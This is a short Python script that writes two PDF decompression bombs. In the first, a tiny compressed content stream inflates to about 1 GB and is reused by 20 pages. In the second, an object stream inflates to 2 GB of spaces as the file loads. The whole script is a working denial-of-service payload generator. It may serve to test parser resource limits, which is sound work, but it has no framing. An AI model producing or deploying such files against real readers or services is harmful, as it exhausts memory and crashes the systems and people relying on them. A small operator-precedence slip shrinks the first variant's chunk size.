# Writes PDF bombs: A = one content stream inflating to GB, shared by many pages; B = an object stream inflating at load.
import zlib, sys
def deflate(pattern, total, head=b''):
    c = zlib.compressobj(9); out = [c.compress(head)]; chunk = pattern * (16 << 20 // len(pattern)); left = total
    while left > 0:
        piece = chunk[:min(len(chunk), left)]; out.append(c.compress(piece)); left -= len(piece)
    out.append(c.flush()); return b''.join(out)
def pdf(objs):
    out = bytearray(b'%PDF-1.7\n%\xe2\xe3\xcf\xd3\n'); offs = []
    for i, body in enumerate(objs, 1):
        offs.append(len(out)); out += b'%d 0 obj\n' % i + body + b'\nendobj\n'
    x = len(out); out += b'xref\n0 %d\n0000000000 65535 f \n' % (len(objs) + 1)
    for o in offs: out += b'%010d 00000 n \n' % o
    out += b'trailer\n<< /Size %d /Root 1 0 R >>\nstartxref\n%d\n%%%%EOF\n' % (len(objs) + 1, x); return bytes(out)
GB = 1 << 30
# A: 1 Root, 2 Pages, 3 content, 4.. pages
n = 20; s = deflate(b'0 0 m 1 1 l S\n', 1 * GB)
objs = [b'<< /Type /Catalog /Pages 2 0 R >>', b'<< /Type /Pages /Kids [%s] /Count %d >>' % (b' '.join(b'%d 0 R' % (4 + i) for i in range(n)), n),
        b'<< /Length %d /Filter /FlateDecode >>\nstream\n' % len(s) + s + b'\nendstream']
objs += [b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] /Contents 3 0 R >>'] * n
open(sys.argv[1] + '/bombA.pdf', 'wb').write(pdf(objs))
# B: object stream claiming 1 object, its data 2 GB of spaces
s = deflate(b' ', 2 * GB, head=b'5 0 ')  # the header (object 5 at offset 0), then /First 4
objs = [b'<< /Type /Catalog /Pages 2 0 R >>', b'<< /Type /Pages /Kids [3 0 R] /Count 1 >>', b'<< /Type /Page /Parent 2 0 R /MediaBox [0 0 100 100] /Contents 4 0 R >>',
        b'<< /Length 13 >>\nstream\n0 0 m 1 1 l S\nendstream',
        b'<< /Type /ObjStm /N 1 /First 4 /Length %d /Filter /FlateDecode >>\nstream\n' % len(s) + s + b'\nendstream']
open(sys.argv[1] + '/bombB.pdf', 'wb').write(pdf(objs))
